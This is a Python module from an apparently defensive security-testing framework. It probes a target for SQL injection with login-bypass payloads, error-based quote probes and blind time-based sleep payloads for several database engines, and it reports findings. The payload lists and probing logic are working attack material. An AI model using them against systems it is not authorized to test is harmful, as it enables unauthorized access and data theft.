"""Attack: SQL injection. Three techniques, one vuln class (one defense_id):

  1. auth bypass  — login payloads that turn the WHERE clause always-true
     (needs `target.login`).
  2. error-based  — a lone quote that makes the DB spill a SQL error
     (needs `target.sqli`: an injectable endpoint + param).
  3. blind time-based — a payload that makes the DB sleep; confirmed by the
     response taking the extra time vs a control (needs `target.sqli`). This is
     the one that still works when there's no visible output and no error — the
     backbone of real-world SQLi.

Every success detector is a pure function tested with fixtures; `run` does the
I/O. Point this only at an authorized, deliberately vulnerable lab or your own
app."""
from __future__ import annotations

import time
import urllib.parse

from ..attack import Attack, Finding, register

# --- technique 1: auth bypass -------------------------------------------------

# Classic login-bypass payloads: each tries to turn the WHERE clause always-true.
LOGIN_BYPASS_PAYLOADS = [
    "' OR 1=1--",
    "admin'--",
    "' OR '1'='1' --",
    "') OR ('1'='1",
]


def _deep_has_key(obj, key: str) -> bool:
    if isinstance(obj, dict):
        return key in obj or any(_deep_has_key(v, key) for v in obj.values())
    if isinstance(obj, list):
        return any(_deep_has_key(v, key) for v in obj)
    return False


def looks_authenticated(resp) -> bool:
    """Heuristic that a login succeeded: a 200 carrying a session cookie or an
    auth token in the JSON. Tuned for lab apps (e.g. Juice Shop returns an
    'authentication' object with a 'token'); a failed login returns 401."""
    if resp.status != 200:
        return False
    if "session" in resp.header("set-cookie").lower():
        return True
    data = resp.json
    return _deep_has_key(data, "token") or _deep_has_key(data, "authentication")


# --- technique 2: error-based -------------------------------------------------

# Fragments that only appear when a database error reaches the response. Matched
# case-insensitively. These are strong, low-false-positive signals of injection.
SQL_ERROR_SIGNS = [
    "sql syntax", "syntax error at or near", "unterminated quoted string",
    "quoted string not properly terminated", "sqlite", "sqlstate", "ora-0",
    "pg_query", "mysql_fetch", "psqlexception", "sqlexception", "odbc",
    "you have an error in your sql",
]


def looks_like_sql_error(body) -> tuple[bool, str]:
    """Pure: does the response contain a database error fragment? A raw SQL error
    reaching the client means our quote broke the query — injectable."""
    low = (body or "").lower()
    for sign in SQL_ERROR_SIGNS:
        if sign in low:
            return True, f"database error leaked to the response ({sign!r}) — the quote broke the query"
    return False, "no SQL error surfaced"


# --- technique 3: blind time-based --------------------------------------------

# {s} = seconds to sleep. One per major engine, since we don't know the backend.
TIME_PAYLOADS = [
    "1' AND SLEEP({s})-- -",               # MySQL/MariaDB, string context
    "1' AND pg_sleep({s})-- -",            # PostgreSQL
    "1'; WAITFOR DELAY '0:0:{s}'-- -",     # MSSQL
    "1 AND SLEEP({s})",                    # MySQL, numeric context
    "1) AND SLEEP({s})-- -",               # numeric, parenthesised
]


def is_time_based(control_s: float, injected_s: float, sleep_s: float) -> tuple[bool, str]:
    """Pure: was the sleep payload's response delayed by ~sleep_s versus a control
    request? Requires the injected time to clear the sleep AND to exceed the
    control by most of it, so ordinary jitter on a fast control doesn't trigger."""
    delta = injected_s - control_s
    if injected_s >= sleep_s and delta >= sleep_s * 0.8:
        return True, f"sleep payload delayed the response {delta:.1f}s (control {control_s:.2f}s) — time-based SQLi"
    return False, f"no injected delay (control {control_s:.2f}s, injected {injected_s:.2f}s)"


@register
class SqliAttack(Attack):
    name = "sqli"

    def run(self, target) -> list[Finding]:
        findings: list[Finding] = []
        login = getattr(target, "login", None)
        if login:
            findings.extend(self._auth_bypass(target, login))
        inj = getattr(target, "sqli", None)
        if inj:
            findings.extend(self._injection(target, inj))
        return findings

    def _auth_bypass(self, target, login) -> list[Finding]:
        for payload in LOGIN_BYPASS_PAYLOADS:
            resp = target.post_json(login["path"], {
                login["user_field"]: payload,
                login["pass_field"]: payload,
            })
            if looks_authenticated(resp):
                return [Finding("sqli", "login", "critical", passed=False,
                                defense_id="sqli", detail=f"payload {payload!r} bypassed login")]
        return [Finding("sqli", "login", "critical", passed=True, defense_id="sqli")]

    def _injection(self, target, cfg) -> list[Finding]:
        param = cfg.get("param", "q")
        method = (cfg.get("method") or "GET").upper()
        sleep_s = float(cfg.get("sleep_seconds", 5))
        findings: list[Finding] = []

        # error-based: a single quote should not reach the DB as syntax.
        resp = self._send(target, cfg["path"], param, method, "'")
        err, reason = looks_like_sql_error(resp.body)
        findings.append(Finding("sqli", f"{cfg['path']} [{param}] error-based", "critical",
                                passed=not err, defense_id="sqli", detail=reason))

        # blind time-based: control first, then each engine's sleep until one bites.
        control_s = self._timed(target, cfg["path"], param, method, "1")
        for payload in (p.format(s=int(sleep_s)) for p in TIME_PAYLOADS):
            injected_s = self._timed(target, cfg["path"], param, method, payload)
            delayed, why = is_time_based(control_s, injected_s, sleep_s)
            if delayed:
                return findings + [Finding("sqli", f"{cfg['path']} [{param}] time-based", "critical",
                                           passed=False, defense_id="sqli", detail=f"{why}; payload {payload!r}")]
        findings.append(Finding("sqli", f"{cfg['path']} [{param}] time-based", "critical",
                                passed=True, defense_id="sqli", detail="no measurable delay from sleep payloads"))
        return findings

    @staticmethod
    def _send(target, path, param, method, value):
        if method == "POST":
            return target.post_json(path, {param: value})
        query = urllib.parse.urlencode({param: value})
        sep = "&" if "?" in path else "?"
        return target.get(f"{path}{sep}{query}")

    def _timed(self, target, path, param, method, value) -> float:
        start = time.monotonic()
        self._send(target, path, param, method, value)
        return time.monotonic() - start
